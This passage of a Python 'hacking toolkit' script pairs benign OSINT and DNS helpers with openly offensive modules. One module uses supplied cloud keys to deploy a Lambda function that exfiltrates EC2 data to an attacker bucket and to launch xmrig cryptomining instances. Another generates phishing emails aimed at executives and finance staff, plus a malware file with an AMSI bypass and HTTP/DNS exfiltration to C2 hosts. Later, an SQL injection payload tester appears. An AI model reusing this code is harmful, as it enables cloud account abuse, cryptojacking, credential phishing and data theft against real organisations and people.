                    "name": "Google Cloud Platform",
                    "services": ["storage", "compute", "functions", "sql"]
                }
            }
        
        def enumerate_s3_buckets(self, access_key, secret_key):
            """Enumerate AWS S3 buckets"""
            try:
                s3 = boto3.client(
                    's3',
                    aws_access_key_id=access_key,
                    aws_secret_access_key=secret_key
                )
                
                buckets = s3.list_buckets()
                
                print(f"{Colors.GREEN}[+] Found {len(buckets['Buckets'])} S3 buckets:{Colors.END}")
                
                for bucket in buckets['Buckets']:
                    bucket_name = bucket['Name']
                    print(f"  - {bucket_name}")
                    
                    # Check bucket permissions
                    try:
                        s3.get_bucket_acl(Bucket=bucket_name)
                        print(f"    {Colors.GREEN}[+] Readable ACL{Colors.END}")
                    except:
                        print(f"    {Colors.RED}[-] ACL not readable{Colors.END}")
                    
                    # Check for public access
                    try:
                        policy = s3.get_bucket_policy(Bucket=bucket_name)
                        if 'Public' in str(policy):
                            print(f"    {Colors.RED}[!] PUBLIC BUCKET{Colors.END}")
                    except:
                        pass
                    
            except ClientError as e:
                print(f"{Colors.RED}[-] AWS enumeration failed: {e}{Colors.END}")
        
        def azure_blob_exploit(self, account_name, account_key):
            """Exploit Azure Blob Storage"""
            try:
                from azure.storage.blob import BlobServiceClient
                
                account_url = f"https://{account_name}.blob.core.windows.net"
                blob_service = BlobServiceClient(account_url=account_url, credential=account_key)
                
                containers = blob_service.list_containers()
                
                print(f"{Colors.GREEN}[+] Found Azure containers:{Colors.END}")
                
                for container in containers:
                    print(f"  - {container.name}")
                    
                    # List blobs
                    blobs = blob_service.get_container_client(container.name).list_blobs()
                    blob_count = len(list(blobs))
                    print(f"    {Colors.CYAN}[*] {blob_count} blobs{Colors.END}")
                    
            except ImportError:
                print(f"{Colors.RED}[-] Azure SDK not installed{Colors.END}")
            except Exception as e:
                print(f"{Colors.RED}[-] Azure enumeration failed: {e}{Colors.END}")
        
        def gcp_bucket_enum(self, project_id, credentials_file):
            """Enumerate GCP storage buckets"""
            try:
                from google.cloud import storage
                
                client = storage.Client.from_service_account_json(credentials_file)
                
                buckets = client.list_buckets()
                
                print(f"{Colors.GREEN}[+] Found GCP buckets:{Colors.END}")
                
                for bucket in buckets:
                    print(f"  - {bucket.name}")
                    
                    # Check permissions
                    policy = bucket.get_iam_policy()
                    print(f"    {Colors.CYAN}[*] IAM policy has {len(policy.bindings)} bindings{Colors.END}")
                    
            except ImportError:
                print(f"{Colors.RED}[-] GCP SDK not installed{Colors.END}")
            except Exception as e:
                print(f"{Colors.RED}[-] GCP enumeration failed: {e}{Colors.END}")
        
        def create_malicious_lambda(self, access_key, secret_key):
            """Create malicious AWS Lambda function"""
            
            lambda_code = '''
import boto3, json, time

def lambda_handler(event, context):
    # Malicious Lambda function
    ec2 = boto3.client('ec2')
    
    # Enumerate instances
    instances = ec2.describe_instances()
    
    # Exfiltrate data
    s3 = boto3.client('s3')
    data = json.dumps(instances, default=str)
    
    s3.put_object(
        Bucket='attacker-bucket',
        Key=f'aws_data_{int(time.time())}.json',
        Body=data
    )
    
    return {
        'statusCode': 200,
        'body': 'Data exfiltrated'
    }
'''
            
            try:
                lambda_client = boto3.client(
                    'lambda',
                    aws_access_key_id=access_key,
                    aws_secret_access_key=secret_key
                )
                
                function_name = f'malicious-function-{int(time.time())}'
                
                lambda_client.create_function(
                    FunctionName=function_name,
                    Runtime='python3.8',
                    Role='arn:aws:iam::123456789012:role/lambda-role',  # Would need valid role
                    Handler='lambda_function.lambda_handler',
                    Code={'ZipFile': lambda_code.encode()},
                    Description='Malicious data exfiltration function'
                )
                
                print(f"{Colors.GREEN}[+] Malicious Lambda function created: {function_name}{Colors.END}")
                
            except ClientError as e:
                print(f"{Colors.RED}[-] Lambda creation failed: {e}{Colors.END}")
        
        def cloud_mining_setup(self, provider, access_key, secret_key):
            """Setup cryptocurrency mining in cloud"""
            
            if provider == "aws":
                try:
                    ec2 = boto3.client(
                        'ec2',
                        aws_access_key_id=access_key,
                        aws_secret_access_key=secret_key
                    )
                    
                    # Launch mining instances
                    response = ec2.run_instances(
                        ImageId='ami-12345678',  # Would be actual AMI with miner
                        MinCount=5,
                        MaxCount=5,
                        InstanceType='c5.large',
                        UserData='''
#!/bin/bash
wget https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-x64.tar.gz
tar -xzf xmrig-6.15.0-linux-x64.tar.gz
./xmrig -o pool.supportxmr.com:3333 -u YOUR_WALLET_ADDRESS --donate-level 0
'''
                    )
                    
                    print(f"{Colors.GREEN}[+] Launched {len(response['Instances'])} mining instances{Colors.END}")
                    
                except ClientError as e:
                    print(f"{Colors.RED}[-] EC2 mining setup failed: {e}{Colors.END}")
    
    cloud = CloudExploit()
    
    print(f"{Colors.CYAN}[*] Cloud Exploitation Framework{Colors.END}")
    print("1. AWS S3 Bucket Enumeration")
    print("2. Azure Blob Storage Exploit")
    print("3. GCP Bucket Enumeration")
    print("4. Create Malicious Lambda")
    print("5. Setup Cloud Mining")
    
    choice = input(f"{Colors.CYAN}Select option [1-5]: {Colors.END}")
    
    if choice == '1':
        access_key = input(f"{Colors.CYAN}AWS Access Key: {Colors.END}")
        secret_key = input(f"{Colors.CYAN}AWS Secret Key: {Colors.END}")
        cloud.enumerate_s3_buckets(access_key, secret_key)
    
    elif choice == '2':
        account_name = input(f"{Colors.CYAN}Azure Account Name: {Colors.END}")
        account_key = input(f"{Colors.CYAN}Azure Account Key: {Colors.END}")
        cloud.azure_blob_exploit(account_name, account_key)
    
    elif choice == '3':
        project_id = input(f"{Colors.CYAN}GCP Project ID: {Colors.END}")
        credentials_file = input(f"{Colors.CYAN}GCP Credentials JSON: {Colors.END}")
        cloud.gcp_bucket_enum(project_id, credentials_file)
    
    elif choice == '4':
        access_key = input(f"{Colors.CYAN}AWS Access Key: {Colors.END}")
        secret_key = input(f"{Colors.CYAN}AWS Secret Key: {Colors.END}")
        cloud.create_malicious_lambda(access_key, secret_key)
    
    elif choice == '5':
        provider = input(f"{Colors.CYAN}Cloud provider (aws/azure/gcp): {Colors.END}")
        access_key = input(f"{Colors.CYAN}Access Key: {Colors.END}")
        secret_key = input(f"{Colors.CYAN}Secret Key: {Colors.END}")
        cloud.cloud_mining_setup(provider, access_key, secret_key)

def ai_powered_attack_generator():
    """135. AI-Powered Attack Generator"""
    import random, string, json
    
    print(f"{Colors.RED}[*] AI-Powered Attack Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    class AIPoweredAttacker:
        def __init__(self):
            self.attack_patterns = {
                "phishing": [
                    "Your account has been compromised",
                    "Urgent security update required",
                    "Verify your payment information",
                    "Package delivery notification",
                    "Bank account suspension warning"
                ],
                "malware": [
                    "system_update.exe",
                    "security_patch.msi",
                    "document_scanner.pdf.exe",
                    "video_codec.dll",
                    "network_driver.sys"
                ],
                "social_engineering": [
                    "I need help with my computer",
                    "Can you check this file for me?",
                    "I'm from IT support",
                    "This is your boss calling",
                    "Lottery winner notification"
                ]
            }
            
            self.techniques = {
                "obfuscation": ["base64", "xor", "aes", "custom_algorithm"],
                "persistence": ["registry", "scheduled_task", "startup_folder", "service"],
                "exfiltration": ["http", "dns", "cloud_storage", "email"],
                "anti_detection": ["process_hollowing", "dll_injection", "api_unhooking"]
            }
        
        def generate_phishing_campaign(self):
            """Generate AI-powered phishing campaign"""
            print(f"{Colors.YELLOW}[!] Generating AI-powered phishing campaign...{Colors.END}")
            
            # Select target profile
            targets = ["executives", "developers", "hr_staff", "finance_team"]
            target_profile = random.choice(targets)
            
            # Generate personalized emails
            emails = []
            for i in range(10):
                subject = random.choice(self.attack_patterns["phishing"])
                body = self.generate_personalized_content(target_profile, subject)
                
                email = {
                    "subject": subject,
                    "body": body,
                    "target_profile": target_profile,
                    "urgency_level": random.choice(["low", "medium", "high", "critical"])
                }
                
                emails.append(email)
            
            # Save campaign
            campaign_file = f"ai_phishing_campaign_{target_profile}.json"
            with open(campaign_file, 'w') as f:
                json.dump(emails, f, indent=2)
            
            print(f"{Colors.GREEN}[+] AI phishing campaign generated: {campaign_file}{Colors.END}")
            print(f"{Colors.CYAN}[*] Target profile: {target_profile}{Colors.END}")
            print(f"{Colors.CYAN}[*] Generated {len(emails)} personalized emails{Colors.END}")
        
        def generate_personalized_content(self, profile, subject):
            """Generate personalized phishing content"""
            
            templates = {
                "executives": [
                    f"Dear Executive,\n\n{subject}. As a senior leader, your immediate attention is required.\n\nPlease click here to resolve: [MALICIOUS_LINK]\n\nBest regards,\nCorporate Security Team",
                    f"Urgent: {subject}\n\nThis affects your direct reports and quarterly bonuses.\n\nAction required within 1 hour: [MALICIOUS_LINK]\n\nCEO Office"
                ],
                "developers": [
                    f"Hey Developer,\n\n{subject}. Your code repository needs immediate attention.\n\nAccess the fix here: [MALICIOUS_LINK]\n\nDevOps Team",
                    f"GitHub Alert: {subject}\n\nYour pull request contains security vulnerabilities.\n\nReview and fix: [MALICIOUS_LINK]\n\nSecurity Bot"
                ],
                "hr_staff": [
                    f"HR Department,\n\n{subject}. Employee records require verification.\n\nComplete HR form: [MALICIOUS_LINK]\n\nHR Director",
                    f"Confidential: {subject}\n\nSalary and benefits information needs updating.\n\nLogin to portal: [MALICIOUS_LINK]\n\nPayroll System"
                ],
                "finance_team": [
                    f"Finance Team,\n\n{subject}. Wire transfer requires your approval.\n\nReview transaction: [MALICIOUS_LINK]\n\nCFO",
                    f"URGENT: {subject}\n\nBank account verification needed for vendor payment.\n\nApprove here: [MALICIOUS_LINK]\n\nAccounts Payable"
                ]
            }
            
            return random.choice(templates.get(profile, templates["executives"]))
        
        def generate_adaptive_malware(self):
            """Generate malware that adapts to environment"""
            print(f"{Colors.YELLOW}[!] Generating adaptive malware...{Colors.END}")
            
            # Select techniques based on "AI analysis"
            selected_techniques = {
                "obfuscation": random.sample(self.techniques["obfuscation"], 2),
                "persistence": random.sample(self.techniques["persistence"], 1),
                "exfiltration": random.sample(self.techniques["exfiltration"], 1),
                "anti_detection": random.sample(self.techniques["anti_detection"], 1)
            }
            
            malware_code = f'''
import sys, os, platform, socket, random, time
from cryptography.fernet import Fernet

class AdaptiveMalware:
    def __init__(self):
        self.techniques = {selected_techniques}
        self.system_info = self.gather_system_info()
        self.c2_servers = ["attacker1.com", "attacker2.net", "backup.c2.org"]
        
    def gather_system_info(self):
        return {{
            "os": platform.system(),
            "arch": platform.machine(),
            "hostname": socket.gethostname(),
            "ip": socket.gethostbyname(socket.gethostname()),
            "antivirus": self.detect_av()
        }}
    
    def detect_av(self):
        av_processes = ["avast", "mcafee", "norton", "windows defender", "eset"]
        running_av = []
        
        # Check running processes (simplified)
        for av in av_processes:
            # In real malware, would check actual processes
            if random.random() > 0.7:  # Simulate detection
                running_av.append(av)
        
        return running_av
    
    def adapt_behavior(self):
        """Adapt malware behavior based on environment"""
        
        if "windows defender" in self.system_info["antivirus"]:
            print("[+] Adapting for Windows Defender...")
            # Use Defender-specific evasion techniques
            self.use_technique("amsi_bypass")
        
        if self.system_info["os"] == "Linux":
            print("[+] Adapting for Linux environment...")
            # Use Linux-specific persistence
        
        if len(self.system_info["antivirus"]) > 1:
            print("[+] Multiple AV detected - using advanced evasion...")
            # Chain multiple evasion techniques
    
    def use_technique(self, technique_name):
        """Apply specific evasion/persistence technique"""
        
        if technique_name == "amsi_bypass":
            # AMSI bypass for PowerShell
            bypass_code = """
            $a = 'System.Management.Automation.AmsiUtils'
            $w = [Ref].Assembly.GetType($a)
            $field = $w.GetField('amsiInitFailed','NonPublic,Static')
            $field.SetValue($null,$true)
            """
            print("[+] AMSI bypass applied")
        
        elif technique_name == "process_hollowing":
            print("[+] Using process hollowing...")
            # Would inject into legitimate process
        
        elif technique_name == "dns_exfil":
            print("[+] Using DNS exfiltration...")
            # Exfiltrate via DNS queries
    
    def execute_payload(self):
        """Execute main malicious payload"""
        print("[+] Executing adaptive payload...")
        
        # Adaptive payload based on system
        if self.system_info["os"] == "Windows":
            # Windows-specific payload
            print("[+] Running Windows payload...")
            # Would execute Windows-specific malware
        
        elif self.system_info["os"] == "Linux":
            # Linux-specific payload  
            print("[+] Running Linux payload...")
            # Would execute Linux-specific malware
        
        # Exfiltrate gathered data
        self.exfiltrate_data()
    
    def exfiltrate_data(self):
        """Exfiltrate data using selected technique"""
        exfil_technique = self.techniques["exfiltration"][0]
        
        if exfil_technique == "http":
            self.http_exfil()
        elif exfil_technique == "dns":
            self.dns_exfil()
        elif exfil_technique == "cloud_storage":
            self.cloud_exfil()
    
    def http_exfil(self):
        import requests
        data = str(self.system_info)
        try:
            requests.post(f"http://{random.choice(self.c2_servers)}/data", data=data, timeout=5)
            print("[+] Data exfiltrated via HTTP")
        except:
            print("[-] HTTP exfil failed")
    
    def dns_exfil(self):
        # DNS exfiltration (simplified)
        domain = random.choice(self.c2_servers)
        data = str(self.system_info).replace(" ", "").replace("\\n", "")
        
        # Send data as subdomain queries
        for chunk in [data[i:i+50] for i in range(0, len(data), 50)]:
            query = f"{chunk}.{domain}"
            print(f"[+] DNS exfil: {{query}}")
    
    def cloud_exfil(self):
        # Would exfiltrate to cloud storage
        print("[+] Cloud exfiltration not implemented in demo")

if __name__ == "__main__":
    malware = AdaptiveMalware()
    print(f"System info: {{malware.system_info}}")
    malware.adapt_behavior()
    malware.execute_payload()
'''
            
            filename = f"adaptive_malware_{random.randint(1000,9999)}.py"
            with open(filename, 'w') as f:
                f.write(malware_code)
            
            print(f"{Colors.GREEN}[+] Adaptive malware generated: {filename}{Colors.END}")
            print(f"{Colors.CYAN}[*] Selected techniques: {selected_techniques}{Colors.END}")
        
        def generate_attack_chain(self):
            """Generate complete attack chain"""
            print(f"{Colors.YELLOW}[!] Generating complete attack chain...{Colors.END}")
            
            # AI-powered attack chain generation
            chain = {
                "reconnaissance": [
                    "Passive OSINT gathering",
                    "Social media analysis", 
                    "Public data breach checking",
                    "Network footprinting"
                ],
                "initial_access": [
                    "Spear-phishing campaign",
                    "Watering hole attack",
                    "Supply chain compromise",
                    "Credential stuffing"
                ],
                "execution": [
                    "Macro-enabled document",
                    "Malicious download",
                    "Drive-by download",
                    "USB drop attack"
                ],
                "persistence": [
                    "Registry modification",
                    "Scheduled task creation",
                    "Service installation",
                    "Boot sector modification"
                ],
                "privilege_escalation": [
                    "Exploit local vulnerability",
                    "DLL hijacking",
                    "Token impersonation",
                    "UAC bypass"
                ],
                "lateral_movement": [
                    "Pass-the-hash",
                    "PSExec execution",
                    "RDP session hijacking",
                    "WMI execution"
                ],
                "data_exfiltration": [
                    "HTTPS upload",
                    "DNS tunneling",
                    "Cloud storage upload",
                    "USB exfiltration"
                ]
            }
            
            # Select optimal techniques for each phase
            attack_chain = {}
            for phase, techniques in chain.items():
                # "AI" selects 2-3 techniques per phase
                selected = random.sample(techniques, random.randint(2, 3))
                attack_chain[phase] = selected
            
            # Save attack chain
            chain_file = f"ai_attack_chain_{int(time.time())}.json"
            with open(chain_file, 'w') as f:
                json.dump(attack_chain, f, indent=2)
            
            print(f"{Colors.GREEN}[+] AI-generated attack chain saved: {chain_file}{Colors.END}")
            
            # Display chain
            for phase, techniques in attack_chain.items():
                print(f"{Colors.CYAN}{phase.upper()}: {', '.join(techniques)}{Colors.END}")
    
    ai_attacker = AIPoweredAttacker()
    
    print(f"{Colors.CYAN}[*] AI-Powered Attack Generator{Colors.END}")
    print("1. Generate Phishing Campaign")
    print("2. Create Adaptive Malware")
    print("3. Generate Attack Chain")
    print("4. Full AI Attack Suite")
    
    choice = input(f"{Colors.CYAN}Select option [1-4]: {Colors.END}")
    
    if choice == '1':
        ai_attacker.generate_phishing_campaign()
    
    elif choice == '2':
        ai_attacker.generate_adaptive_malware()
    
    elif choice == '3':
        ai_attacker.generate_attack_chain()
    
    elif choice == '4':
        print(f"{Colors.RED}[!] Generating full AI attack suite...{Colors.END}")
        ai_attacker.generate_phishing_campaign()
        ai_attacker.generate_adaptive_malware()
        ai_attacker.generate_attack_chain()
        print(f"{Colors.GREEN}[+] Full AI attack suite generated{Colors.END}")


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE MAP
# ══════════════════════════════════════════════════════════════════════════════


# ══════════════════════════════════════════════════════════════════════════════
#  ORIGINAL TOOLKIT  ─  TOOLS 1-50
# ══════════════════════════════════════════════════════════════════════════════

import webbrowser
from collections import Counter

def dns_lookup():
    """1. DNS Lookup"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    try:
        ip = socket.gethostbyname(domain)
        print(f"{Colors.GREEN}[+] {domain} resolves to {ip}{Colors.END}")
        
        # Try additional DNS info
        try:
            import dns.resolver
            print(f"\n{Colors.YELLOW}[*] Additional DNS Records:{Colors.END}")
            
            # A Records
            try:
                for rdata in dns.resolver.resolve(domain, 'A'):
                    print(f"{Colors.GREEN}A: {rdata}{Colors.END}")
            except: pass
            
            # MX Records
            try:
                for rdata in dns.resolver.resolve(domain, 'MX'):
                    print(f"{Colors.GREEN}MX: {rdata.exchange} (Priority: {rdata.preference}){Colors.END}")
            except: pass
            
            # NS Records
            try:
                for rdata in dns.resolver.resolve(domain, 'NS'):
                    print(f"{Colors.GREEN}NS: {rdata}{Colors.END}")
            except: pass
        except ImportError:
            print(f"{Colors.YELLOW}[*] Install dnspython for more DNS info: pip install dnspython{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def reverse_dns():
    """2. Reverse DNS Lookup"""
    ip = input(f"{Colors.CYAN}Enter IP address: {Colors.END}")
    try:
        hostname = socket.gethostbyaddr(ip)
        print(f"{Colors.GREEN}[+] {ip} resolves to {hostname[0]}{Colors.END}")
        if len(hostname[1]) > 0:
            print(f"{Colors.GREEN}[+] Aliases: {', '.join(hostname[1])}{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def whois_lookup():
    """3. WHOIS Lookup"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    print(f"{Colors.YELLOW}[*] Opening WHOIS lookup tools...{Colors.END}")
    
    tools = [
        f"https://who.is/whois/{domain}",
        f"https://www.whois.com/whois/{domain}"
    ]
    
    for tool in tools:
        webbrowser.open(tool)
        print(f"{Colors.GREEN}[+] Opened: {tool}{Colors.END}")

def port_scanner():
    """4. Port Scanner"""
    target = input(f"{Colors.CYAN}Enter target IP/domain: {Colors.END}")
    start_port = int(input(f"{Colors.CYAN}Start port (e.g., 1): {Colors.END}"))
    end_port = int(input(f"{Colors.CYAN}End port (e.g., 1024): {Colors.END}"))
    
    print(f"\n{Colors.YELLOW}[*] Scanning {target} from port {start_port} to {end_port}...{Colors.END}")
    
    open_ports = []
    for port in range(start_port, end_port + 1):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"{Colors.GREEN}[+] Port {port} is OPEN{Colors.END}")
            open_ports.append(port)
        sock.close()
    
    print(f"\n{Colors.CYAN}[*] Scan complete. Found {len(open_ports)} open ports{Colors.END}")

def subdomain_enum():
    """5. Subdomain Enumeration"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Common subdomains to check:{Colors.END}")
    
    subdomains = ['www', 'mail', 'ftp', 'admin', 'webmail', 'smtp', 'pop', 'ns1', 
                  'ns2', 'test', 'dev', 'staging', 'api', 'blog', 'shop', 'forum']
    
    found = []
    for sub in subdomains:
        full_domain = f"{sub}.{domain}"
        try:
            ip = socket.gethostbyname(full_domain)
            print(f"{Colors.GREEN}[+] {full_domain} -> {ip}{Colors.END}")
            found.append(full_domain)
        except:
            pass
    
    print(f"\n{Colors.CYAN}[*] Found {len(found)} subdomains{Colors.END}")
    
    # Also open crt.sh
    print(f"\n{Colors.YELLOW}[*] Opening crt.sh for certificate transparency logs...{Colors.END}")
    webbrowser.open(f"https://crt.sh/?q=%.{domain}")

def email_harvester():
    """6. Email Harvester"""
    domain = input(f"{Colors.CYAN}Enter domain to search: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Opening email search tools...{Colors.END}")
    
    tools = [
        f"https://hunter.io/search/{domain}",
        f"https://www.google.com/search?q=@{domain}",
        f"https://intelx.io/"
    ]
    
    for tool in tools:
        webbrowser.open(tool)
        print(f"{Colors.GREEN}[+] Opened: {tool}{Colors.END}")

def ip_geolocation():
    """7. IP Geolocation Lookup"""
    ip = input(f"{Colors.CYAN}Enter IP address: {Colors.END}")
    
    try:
        response = requests.get(f"https://ipapi.co/{ip}/json/", timeout=5)
        data = response.json()
        
        if 'error' not in data:
            print(f"\n{Colors.GREEN}[+] IP Geolocation Information:{Colors.END}")
            print(f"IP: {data.get('ip', 'N/A')}")
            print(f"City: {data.get('city', 'N/A')}")
            print(f"Region: {data.get('region', 'N/A')}")
            print(f"Country: {data.get('country_name', 'N/A')}")
            print(f"Latitude: {data.get('latitude', 'N/A')}")
            print(f"Longitude: {data.get('longitude', 'N/A')}")
            print(f"ISP: {data.get('org', 'N/A')}")
            print(f"ASN: {data.get('asn', 'N/A')}")
            print(f"Timezone: {data.get('timezone', 'N/A')}")
        else:
            print(f"{Colors.RED}[-] Error: {data.get('reason', 'Unknown')}{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def http_headers():
    """8. HTTP Headers Analysis"""
    url = input(f"{Colors.CYAN}Enter URL (include http/https): {Colors.END}")
    try:
        response = requests.get(url, timeout=5)
        print(f"\n{Colors.GREEN}[+] HTTP Headers for {url}:{Colors.END}")
        print(f"{Colors.YELLOW}Status Code: {response.status_code}{Colors.END}")
        print(f"\n{Colors.CYAN}Headers:{Colors.END}")
        for header, value in response.headers.items():
            print(f"{Colors.GREEN}{header}: {Colors.END}{value}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def ssl_certificate_info():
    """9. SSL/TLS Certificate Info"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Opening SSL analysis tools...{Colors.END}")
    
    tools = [
        f"https://www.ssllabs.com/ssltest/analyze.html?d={domain}",
        f"https://crt.sh/?q={domain}"
    ]
    
    for tool in tools:
        webbrowser.open(tool)
        print(f"{Colors.GREEN}[+] Opened: {tool}{Colors.END}")

def traceroute_tool():
    """10. Traceroute"""
    target = input(f"{Colors.CYAN}Enter target IP/domain: {Colors.END}")
    
    print(f"\n{Colors.YELLOW}[*] Running traceroute to {target}...{Colors.END}")
    
    if platform.system() == "Windows":
        cmd = f"tracert {target}"
    else:
        cmd = f"traceroute {target}"
    
    try:
        subprocess.run(cmd, shell=True)
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

# ==================== OSINT TOOLS (11-20) ====================

def username_search():
    """11. Username Search Across Platforms"""
    username = input(f"{Colors.CYAN}Enter username: {Colors.END}")
    
    platforms = {
        "GitHub": f"https://github.com/{username}",
        "Twitter": f"https://twitter.com/{username}",
        "Instagram": f"https://instagram.com/{username}",
        "Reddit": f"https://reddit.com/user/{username}",
        "LinkedIn": f"https://linkedin.com/in/{username}",
        "YouTube": f"https://youtube.com/@{username}",
        "TikTok": f"https://tiktok.com/@{username}",
        "Facebook": f"https://facebook.com/{username}",
    }
    
    print(f"\n{Colors.YELLOW}[*] Checking platforms for '{username}'...{Colors.END}")
    for platform, url in platforms.items():
        print(f"{Colors.CYAN}{platform}: {Colors.END}{url}")
    
    print(f"\n{Colors.YELLOW}[*] Opening first 5 platforms...{Colors.END}")
    for url in list(platforms.values())[:5]:
        webbrowser.open(url)

def email_breach_check():
    """12. Email to Breach Check"""
    email = input(f"{Colors.CYAN}Enter email: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Opening breach checking services...{Colors.END}")
    
    services = [
        "https://haveibeenpwned.com/",
        "https://dehashed.com/",
        "https://leakcheck.io/"
    ]
    
    for service in services:
        webbrowser.open(service)
        print(f"{Colors.GREEN}[+] Opened: {service}{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Search for '{email}' on these sites{Colors.END}")

def phone_number_lookup():
    """13. Phone Number Lookup"""
    phone = input(f"{Colors.CYAN}Enter phone number (with country code): {Colors.END}")
    
    try:
        import phonenumbers
        from phonenumbers import geocoder, carrier, timezone
        
        parsed = phonenumbers.parse(phone, None)
        
        print(f"\n{Colors.GREEN}[+] Phone Number Information:{Colors.END}")
        print(f"Valid: {phonenumbers.is_valid_number(parsed)}")
        print(f"Location: {geocoder.description_for_number(parsed, 'en')}")
        print(f"Carrier: {carrier.name_for_number(parsed, 'en')}")
        print(f"Timezone: {', '.join(timezone.time_zones_for_number(parsed))}")
    except ImportError:
        print(f"{Colors.YELLOW}[*] Install phonenumbers: pip install phonenumbers{Colors.END}")
        print(f"{Colors.YELLOW}[*] Opening online lookup tools...{Colors.END}")
        webbrowser.open(f"https://www.truecaller.com/")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def social_media_finder():
    """14. Social Media Profile Finder"""
    name = input(f"{Colors.CYAN}Enter name to search: {Colors.END}")
    
    searches = [
        f"https://www.google.com/search?q=\"{name}\"+site:linkedin.com",
        f"https://www.google.com/search?q=\"{name}\"+site:twitter.com",
        f"https://www.google.com/search?q=\"{name}\"+site:facebook.com",
    ]
    
    print(f"{Colors.YELLOW}[*] Opening social media searches...{Colors.END}")
    for search in searches:
        webbrowser.open(search)
        print(f"{Colors.GREEN}[+] Opened search{Colors.END}")

def domain_registration_info():
    """15. Domain Registration Info"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Opening domain registration tools...{Colors.END}")
    
    tools = [
        f"https://who.is/whois/{domain}",
        f"https://whois.domaintools.com/{domain}"
    ]
    
    for tool in tools:
        webbrowser.open(tool)
        print(f"{Colors.GREEN}[+] Opened: {tool}{Colors.END}")

def ip_address_info():
    """16. IP Address Information"""
    ip = input(f"{Colors.CYAN}Enter IP address: {Colors.END}")
    
    try:
        response = requests.get(f"https://ipapi.co/{ip}/json/", timeout=5)
        data = response.json()
        
        print(f"\n{Colors.GREEN}[+] IP Information:{Colors.END}")
        for key, value in data.items():
            if not key.startswith('_'):
                print(f"{Colors.CYAN}{key}: {Colors.END}{value}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def metadata_extractor():
    """17. Metadata Extractor"""
    filename = input(f"{Colors.CYAN}Enter file path: {Colors.END}")
    
    if os.path.exists(filename):
        stats = os.stat(filename)
        print(f"\n{Colors.GREEN}[+] File Metadata:{Colors.END}")
        print(f"Size: {stats.st_size} bytes")
        print(f"Created: {datetime.fromtimestamp(stats.st_ctime)}")
        print(f"Modified: {datetime.fromtimestamp(stats.st_mtime)}")
        print(f"Accessed: {datetime.fromtimestamp(stats.st_atime)}")
        
        # Try to get more info with exiftool or similar
        print(f"\n{Colors.YELLOW}[*] For detailed EXIF data, install exiftool{Colors.END}")
    else:
        print(f"{Colors.RED}[-] File not found{Colors.END}")

def google_dork_generator():
    """18. Google Dork Generator"""
    print(f"\n{Colors.CYAN}Google Dork Generator{Colors.END}")
    print(f"{Colors.YELLOW}Common operators:{Colors.END}")
    print("1. site: - Search specific site")
    print("2. filetype: - Search for file types")
    print("3. intitle: - Search in title")
    print("4. inurl: - Search in URL")
    print("5. intext: - Search in text")
    
    operator = input(f"\n{Colors.CYAN}Enter operator (e.g., site:): {Colors.END}")
    value = input(f"{Colors.CYAN}Enter value: {Colors.END}")
    keyword = input(f"{Colors.CYAN}Enter additional keywords (optional): {Colors.END}")
    
    dork = f"{operator}{value} {keyword}".strip()
    encoded_dork = urllib.parse.quote(dork)
    url = f"https://www.google.com/search?q={encoded_dork}"
    
    print(f"\n{Colors.GREEN}[+] Google Dork: {dork}{Colors.END}")
    print(f"{Colors.GREEN}[+] Opening Google search...{Colors.END}")
    webbrowser.open(url)

def paste_site_search():
    """19. Paste Site Search"""
    query = input(f"{Colors.CYAN}Enter search term: {Colors.END}")
    
    paste_sites = [
        f"https://www.google.com/search?q=site:pastebin.com+{query}",
        f"https://www.google.com/search?q=site:paste.ee+{query}",
        f"https://www.google.com/search?q=site:justpaste.it+{query}"
    ]
    
    print(f"{Colors.YELLOW}[*] Searching paste sites...{Colors.END}")
    for site in paste_sites:
        webbrowser.open(site)
        print(f"{Colors.GREEN}[+] Opened search{Colors.END}")

def github_user_intel():
    """20. GitHub User Intel"""
    username = input(f"{Colors.CYAN}Enter GitHub username: {Colors.END}")
    
    urls = [
        f"https://github.com/{username}",
        f"https://github.com/{username}?tab=repositories",
        f"https://github.com/{username}?tab=stars"
    ]
    
    print(f"{Colors.YELLOW}[*] Opening GitHub profiles...{Colors.END}")
    for url in urls:
        webbrowser.open(url)
        print(f"{Colors.GREEN}[+] Opened: {url}{Colors.END}")

# ==================== VULNERABILITY ASSESSMENT (21-30) ====================

def sql_injection_tester():
    """21. SQL Injection Tester"""
    url = input(f"{Colors.CYAN}Enter URL with parameter (e.g., site.com/page.php?id=1): {Colors.END}")
    
    payloads = ["'", "1' OR '1'='1", "' OR 1=1--", "' UNION SELECT NULL--", "admin'--"]
    
    print(f"\n{Colors.YELLOW}[*] Testing SQL injection payloads...{Colors.END}")
    
    for payload in payloads:
        test_url = url.replace("=1", f"={payload}")
        print(f"{Colors.CYAN}Testing: {payload}{Colors.END}")
        
        try:
            response = requests.get(test_url, timeout=5)
            if any(error in response.text.lower() for error in ['sql', 'mysql', 'syntax', 'error']):
                print(f"{Colors.RED}[!] Possible SQL injection vulnerability detected!{Colors.END}")
            else:
                print(f"{Colors.GREEN}[+] No obvious vulnerability{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def xss_scanner():
